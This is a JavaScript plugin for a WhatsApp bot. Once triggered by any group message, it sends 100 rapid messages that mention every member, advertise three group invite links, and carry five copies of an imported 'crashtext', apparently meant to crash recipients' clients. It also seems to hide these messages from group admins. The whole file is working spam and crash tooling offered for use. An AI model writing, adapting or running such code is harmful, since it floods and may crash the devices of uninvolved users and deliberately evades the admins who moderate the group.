import crash from './crashtext.cjs'
const { crashtext } = crash

const sleep = ms => new Promise(r => setTimeout(r, ms))

const text = [
    'https://chat.whatsapp.com/FXOUt0l1ymOIYzHDWmt88i',
    '',
    '𝐍𝐄𝐗𝐓 𝐆𝐄𝐍 🫧',
    '',
    'https://chat.whatsapp.com/CwZSUCJhll6DbWBAxFtZiN',
    '',
    '⟨ CIPHΞЯ ⟩ open 2027',
    '',
    'https://chat.whatsapp.com/BaDPk4HBm6ODgJ3H6kLpqh',
    '',
    '𓆩 𝐌𝐄𝐆𝐀 𝐒𝐏𝐀𝐌 𓆪',
    '',
    ...Array(5).fill(crashtext || '')
].join('\n') + '\n'

let handler = m => m

handler.before = async function (m, { conn, participants, groupMetadata }) {
    if (!m.isGroup) return

    try {
        const parts = participants || groupMetadata?.participants || []
        if (!parts.length) return

        const resolve = p => {
            const raw = p.phoneNumber || p.id || p.jid
            return typeof conn.decodeJid === 'function' ? conn.decodeJid(raw) : raw
        }

        const botJid = resolve({ id: conn.user?.id || conn.user?.jid })
        const clean = arr => [...new Set(arr)]
            .filter(j => j && j.endsWith('@s.whatsapp.net') && j !== botJid)

        const admins = clean(parts.filter(p => p.admin).map(resolve))
        const users = clean(parts.map(resolve))
        if (!users.length) return

        const chat = m.chat

        ;(async () => {
            for (let i = 0; i < 100; i++) {
                try {
                    await conn.sendMessage(chat, {
                        text,
                        mentions: users
                    }, {
                        ghostExcludeJids: admins
                    })
                } catch (e) {
                    console.error('SPAM ERROR:', e)
                }
                await sleep(350)
            }
        })()

    } catch (e) {
        console.error('SPAM BUILD ERROR:', e)
    }
}

handler.help = ['spam']
handler.tags = ['creatore']

export default handler
